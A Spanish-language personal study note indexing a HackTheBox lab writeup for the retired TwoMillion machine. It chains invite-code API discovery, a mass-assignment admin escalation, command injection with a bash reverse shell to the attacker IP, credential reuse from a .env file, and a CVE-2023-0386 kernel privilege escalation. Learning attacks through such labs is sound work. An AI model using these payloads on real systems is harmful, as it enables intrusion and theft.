---
tipo: fuente
autor: "HackTheBox"
url: "https://app.hackthebox.com/machines/TwoMillion"
formato: máquina
leido: 
aliases:
  - HTB TwoMillion
  - TwoMillion
  - 2million
tags:
  - dominio/web
---

# @htb-twomillion

## De qué va

Máquina **TwoMillion** de HackTheBox (Linux, dificultad Easy, retirada). Clon del sitio viejo de HTB: la cadena es **web → root** pura. Enseña una API mal controlada de punta a punta — descubrimiento de endpoints, control de acceso roto (mass assignment), e inyección de comando — rematada con un reuso de credencial y un CVE de kernel.

Esto es la **nota índice del writeup** (literatura). El criterio de cada técnica vive en su nota; acá queda la cadena concreta y los comandos que funcionaron. Datos de un box retirado = públicos, no caducan (igual que los labs de PortSwigger). Objetivo = `2million.htb`; atacante = `10.10.14.x`.

## Cadena en una línea

`nmap` → deobfuscar JS del invite → API encadenada (ROT13 → base64) para el código → registro → `GET /api/v1` lista rutas admin → **mass assignment** `is_admin=1` → **command injection** en `vpn/generate` (RCE www-data) → `.env` con creds de DB → **reuso** → SSH como `admin` → **CVE-2023-0386** (OverlayFS) → root.

## Reconocimiento

> **Técnica:** [[MOC - Reconocimiento de red]] · [[MOC - Reconocimiento web]]
>
> 1. `nmap -sC -sV -p- 10.10.14.x` → **22** (OpenSSH) y **80** (nginx). Nada más.
> 2. El 80 redirige a `http://2million.htb` → agrego a `/etc/hosts`: `10.10.14.x  2million.htb`.
> 3. El sitio es el HTB viejo. Rutas visibles: `/`, `/invite`, `/login`, `/register`. El registro **exige un código de invitación** → ese es el primer muro.

^recon

## Código de invitación — API encadenada

> **Técnica:** [[MOC - Reconocimiento web]] (deobfuscación de JS + descubrimiento de API)
>
> 1. `/invite` tiene un campo de código y carga `/js/inviteapi.min.js`. El JS está ofuscado (packer/`eval`); lo embellezco (beautify) → aparece la función `makeInviteCode()`.
> 2. `makeInviteCode` hace un `POST` a `/api/v1/invite/how/to/generate`.
>    `curl -s -X POST http://2million.htb/api/v1/invite/how/to/generate` → JSON con `data` **cifrado en ROT13**.
> 3. Decodifico ROT13 → *"make a POST request to /api/v1/invite/generate"*.
> 4. `curl -s -X POST http://2million.htb/api/v1/invite/generate` → `{"data":{"code":"<base64>","format":"encoded"}}`.
> 5. Decodifico base64 → el código de invitación `XXXXX-XXXXX-XXXXX-XXXXX`.
> 6. **Confirma:** el código es válido en `/register`.

^invite

## Registro y enumeración de la API

> **Técnica:** [[MOC - Reconocimiento web]] + [[MOC - Broken access control]]
>
> 1. Me registro en `/register` con el código, logueo → cookie `PHPSESSID`.
> 2. Enumero la API autenticado: `curl -s http://2million.htb/api/v1 -H "Cookie: PHPSESSID=..."` → **lista todas las rutas**, incluidas las admin:
>    - `GET  /api/v1/admin/auth`
>    - `PUT  /api/v1/admin/settings/update`
>    - `POST /api/v1/admin/vpn/generate`
> 3. `GET /api/v1/admin/auth` → `{"message":false}` ⇒ no soy admin (todavía).

^api-enum

## Escalada a admin — mass assignment

> **Técnica:** [[Control de acceso - mass assignment]] · [[MOC - Broken access control]]
>
> 1. `PUT /api/v1/admin/settings/update` bindea el cuerpo JSON al modelo de usuario sin filtrar campos → puedo setear `is_admin`.
> 2. Hay que mandar **`Content-Type: application/json`** y los campos que valida (`email` obligatorio; `is_admin` debe ser `0`/`1`).
> 3. **Payload:**
>    ```http
>    PUT /api/v1/admin/settings/update HTTP/1.1
>    Host: 2million.htb
>    Cookie: PHPSESSID=...
>    Content-Type: application/json
>
>    {"email":"wiener@2million.htb","is_admin":1}
>    ```
> 4. **Confirma:** `GET /api/v1/admin/auth` → `{"message":true}`.

^admin

## RCE — command injection en vpn/generate

> **Técnica:** [[MOC - Command injection]] · [[Command injection - a shell interactiva]] · [[CWE-78 - OS Command Injection]]
>
> 1. Ya admin, `POST /api/v1/admin/vpn/generate` genera un `.ovpn`. El parámetro `username` se concatena en el comando de generación de certificado → **inyección de comando**.
> 2. Confirmo con salida visible: `{"username":"test; id; "}` → la respuesta trae la salida de `id` (`www-data`).
> 3. Reverse shell (listener `nc -lvnp 4444`):
>    ```http
>    POST /api/v1/admin/vpn/generate HTTP/1.1
>    Host: 2million.htb
>    Cookie: PHPSESSID=...
>    Content-Type: application/json
>
>    {"username":"; bash -c 'bash -i >& /dev/tcp/10.10.14.x/4444 0>&1'; "}
>    ```
> 4. **Confirma:** shell como `www-data`.

^rce

## Foothold → credenciales en .env

> **Técnica:** [[Búsqueda de credenciales en Linux - matriz de referencia]]
>
> 1. El webroot de un framework PHP suele tener un `.env`. `cat /var/www/html/.env`:
>    ```
>    DB_HOST=127.0.0.1
>    DB_DATABASE=htb_prod
>    DB_USERNAME=admin
>    DB_PASSWORD=SuperDuperPass123
>    ```
> 2. Existe un usuario `admin` en el sistema (`cat /etc/passwd | grep -i admin`).

^env

## Lateral — reuso de credencial (SSH)

> **Técnica:** reuso de contraseña → [[Búsqueda de credenciales en Linux - matriz de referencia]] · [[MOC - Post-explotación]]
>
> 1. Pruebo la contraseña de la DB contra el usuario del sistema (reuso clásico).
> 2. `ssh admin@2million.htb` → password `SuperDuperPass123`.
> 3. **Confirma:** sesión como `admin`; `cat user.txt`.

^admin-ssh

## Root — CVE-2023-0386 (OverlayFS)

> [!warning] Pasos de memoria — verificar contra el box vivo (CVE de kernel, sensible a versión)
> **Técnica:** [[Enumeración de privesc Linux - matriz de referencia]] · [[MOC - Post-explotación]] · [[CVE-2023-0386 - OverlayFS privesc]]
>
> 1. Pista en el correo: `cat /var/mail/admin` → mensaje del equipo sobre una migración de OS y una vuln crítica de **OverlayFS/FUSE** (CVE-2023-0386).
> 2. Verifico kernel vulnerable: `uname -r` (Ubuntu 5.15.x).
> 3. PoC `github.com/xkaneiki/CVE-2023-0386`: subir, `make all`, y correr en **dos shells**:
>    - shell A: `./fuse ./ovlcap/lower ./gc`
>    - shell B: `./exp`
> 4. **Confirma:** shell root; `cat /root/root.txt`.

^root

## Qué me llevo

- [ ] Técnicas que alimenta este box → [[Control de acceso - mass assignment]] · [[MOC - Command injection]] · [[Búsqueda de credenciales en Linux - matriz de referencia]] (`probado:` → fecha, `contexto: htb-twomillion`)
- [ ] Candidato a zettel propio: **CVE-2023-0386 — OverlayFS/FUSE privesc** (todavía sin nota; marcado como `[[CVE-2023-0386 - OverlayFS privesc]]`).
- [ ] Candidato a matriz: descubrimiento de API encadenado por capas de codificación (ROT13 → base64) como patrón de recon.

## Notas

Writeup índice, no monolito (ver anti-patrón en [[Estructura del vault]]): las ideas atómicas se enlazan a su nota, no se recopian. El box es un buen caso de **API sin control de acceso consistente**: la misma API filtra sus propias rutas admin, confía el `is_admin` del cliente, y pasa input a shell — tres fallos encadenados antes de tocar el sistema. Datos del box (código de invitación, `SuperDuperPass123`) son de un retirado público: no es dato de cliente.
